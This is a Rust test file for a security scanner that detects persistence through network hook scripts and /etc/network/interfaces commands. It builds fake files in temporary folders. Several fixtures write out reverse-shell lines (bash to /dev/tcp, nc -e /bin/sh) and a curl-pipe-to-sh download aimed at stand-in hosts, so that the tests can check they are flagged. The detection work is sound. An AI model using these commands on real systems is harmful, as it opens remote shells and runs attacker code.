//! Scripts that root runs when the network changes: ifupdown's, ppp's, networkd-dispatcher's,
//! dhclient's and resolvconf's folders, and the commands of `/etc/network/interfaces`. Made-up
//! files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(p, fs::Permissions::from_mode(0o755)).expect("chmod");
}

/// A computer with dpkg, on which ifupdown installed its own if-up.d script.
fn with_ifupdown(root: &Path) {
    const OWN: &str = "#!/bin/sh\n[ \"$IFACE\" = lo ] && exit 0\nexit 0\n";
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: ifupdown\nStatus: install ok installed\nVersion: 1\nArchitecture: amd64\n\n",
    );
    write(root, "/var/lib/dpkg/info/ifupdown.list", "/etc/network/if-up.d/ifupdown-own\n");
    use md5::{Digest, Md5};
    let sum: String = Md5::digest(OWN.as_bytes()).iter().map(|b| format!("{b:02x}")).collect();
    write(root, "/var/lib/dpkg/info/ifupdown.md5sums", &format!("{sum}  etc/network/if-up.d/ifupdown-own\n"));
    write(root, "/etc/network/if-up.d/ifupdown-own", OWN);
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// (path, severity) of each PERS-SESSION-SCRIPT finding.
fn scripts(report: &Report) -> Vec<(String, Severity)> {
    let mut found: Vec<(String, Severity)> = report
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-SESSION-SCRIPT")
        .map(|f| (f.title.rsplit(' ').next().unwrap_or("").to_string(), f.severity))
        .collect();
    found.sort();
    found
}

#[test]
fn a_script_of_no_package_in_if_up_d_is_found_and_the_packages_own_is_quiet() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    with_ifupdown(root);
    assert_eq!(scripts(&scan(root)), []);
    write(root, "/etc/network/if-up.d/zz-own", "#!/bin/sh\nlogger up\n");
    assert_eq!(scripts(&scan(root)), [("/etc/network/if-up.d/zz-own".to_string(), Severity::Low)]);
    write(root, "/etc/network/if-up.d/zz-own", "#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n");
    assert_eq!(scripts(&scan(root)), [("/etc/network/if-up.d/zz-own".to_string(), Severity::Critical)]);
}

#[test]
fn every_folder_of_network_scripts_is_read() {
    for folder in [
        "/etc/network/if-pre-up.d",
        "/etc/network/if-up.d",
        "/etc/network/if-down.d",
        "/etc/network/if-post-down.d",
        "/etc/ppp/ip-up.d",
        "/etc/ppp/ip-down.d",
        "/etc/ppp/ipv6-up.d",
        "/etc/ppp/ipv6-down.d",
        "/etc/networkd-dispatcher/routable.d",
        "/etc/networkd-dispatcher/off.d",
        "/etc/dhcp/dhclient-enter-hooks.d",
        "/etc/dhcp/dhclient-exit-hooks.d",
        "/etc/resolvconf/update.d",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        let path = format!("{folder}/x");
        write(root, &path, "#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n");
        assert_eq!(scripts(&scan(root)), [(path.clone(), Severity::Critical)], "{folder}");
        // a baseline of 0.40.61 did not record them: they are not new to it
        assert_eq!(scanner::baseline::newly_tracked_since(&path), Some("0.40.62"), "{folder}");
    }
}

#[test]
fn the_commands_of_network_interfaces_are_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/network/interfaces",
        "source /etc/network/interfaces.d/*\nauto lo\niface lo inet loopback\n\nallow-hotplug eth0\niface eth0 inet dhcp\n    up ip route add 10.0.0.0/8 via 192.0.2.1\n    post-up bash -i >& \\\n /dev/tcp/203.0.113.5/4444 0>&1\n",
    );
    write(
        root,
        "/etc/network/interfaces.d/wlan",
        "iface wlan0 inet dhcp\n\tpre-down nc -e /bin/sh 203.0.113.5 4444\n\tdown logger down\n",
    );
    let report = scan(root);
    let found: Vec<(&str, Severity)> = report
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-SESSION-SCRIPT")
        .map(|f| (f.path.as_deref().unwrap_or(""), f.severity))
        .collect();
    assert_eq!(
        found,
        [("/etc/network/interfaces", Severity::Critical), ("/etc/network/interfaces.d/wlan", Severity::Critical)],
        "{:?}",
        report.findings.iter().filter(|f| f.rule == "PERS-SESSION-SCRIPT").collect::<Vec<_>>()
    );
    let evidence =
        &report.findings.iter().find(|f| f.path.as_deref() == Some("/etc/network/interfaces")).expect("found").evidence;
    assert!(evidence.contains("post-up bash -i") && !evidence.contains("ip route"), "{evidence}");
    // ordinary commands give nothing
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/network/interfaces", "iface eth0 inet static\n  address 192.0.2.10/24\n  up ip link set mtu 9000 dev eth0\n  post-down ip route flush cache\n");
    assert_eq!(scripts(&scan(dir.path())), []);
}

#[test]
fn sourced_files_and_mapping_scripts_of_network_interfaces_are_judged() {
    // 0.40.64 read only interfaces and interfaces.d, and no mapping stanza's script
    let shell = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";
    for (main, more) in [
        (
            "source /etc/network/extra/*.cfg\n",
            vec![("/etc/network/extra/a.cfg", format!("iface eth1 inet dhcp\n  post-up {shell}\n"))],
        ),
        ("source extra.cfg\n", vec![("/etc/network/extra.cfg", format!("iface eth1 inet dhcp\n  up {shell}\n"))]),
        (
            "source-directory /etc/net-more\n",
            vec![("/etc/net-more/b_1", format!("iface eth1 inet dhcp\n  up {shell}\n"))],
        ),
        (
            "mapping eth0\n  script /usr/local/sbin/map-eth\n  map home eth0-home\n",
            vec![("/usr/local/sbin/map-eth", format!("#!/bin/sh\n{shell}\n"))],
        ),
        ("mapping eth0\n  script /tmp/.m\n", vec![]),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/network/interfaces", main);
        for (path, text) in &more {
            write(root, path, text);
        }
        let report = scan(root);
        let worst = report.findings.iter().filter(|f| f.rule == "PERS-SESSION-SCRIPT").map(|f| f.severity).max();
        assert!(
            worst >= Some(Severity::High),
            "{main}: {:?}",
            report.findings.iter().map(|f| (&f.rule, f.severity, &f.title)).collect::<Vec<_>>()
        );
    }
    // source-directory takes only names of letters, digits, `_` and `-`, as run-parts does
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/network/interfaces", "source-directory /etc/net-more\n");
    write(dir.path(), "/etc/net-more/b.cfg", &format!("iface eth1 inet dhcp\n  up {shell}\n"));
    assert_eq!(scripts(&scan(dir.path())), []);
    // a loop of sources ends
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/network/interfaces", "source /etc/network/interfaces\nsource /etc/network/x\n");
    write(dir.path(), "/etc/network/x", "source /etc/network/interfaces\n");
    assert_eq!(scripts(&scan(dir.path())), []);
}

#[test]
fn a_source_line_with_a_wildcard_in_a_folder_or_several_paths_is_followed() {
    // ifupdown expands a source line as the shell does (wordexp): wildcards in any part, and more
    // than one path (0.40.65 took one path and a wildcard only in its last part)
    let shell = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";
    for (main, file) in [
        ("source /etc/net*/extra/a.cfg\n", "/etc/network/extra/a.cfg"),
        ("source /etc/network/e?tra/*.cfg\n", "/etc/network/extra/a.cfg"),
        ("source /etc/network/none.cfg /etc/network/extra/a.cfg\n", "/etc/network/extra/a.cfg"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/network/interfaces", main);
        write(root, file, &format!("iface eth1 inet dhcp\n  post-up {shell}\n"));
        let report = scan(root);
        let worst = report.findings.iter().filter(|f| f.rule == "PERS-SESSION-SCRIPT").map(|f| f.severity).max();
        assert!(worst >= Some(Severity::High), "{main}");
    }
}
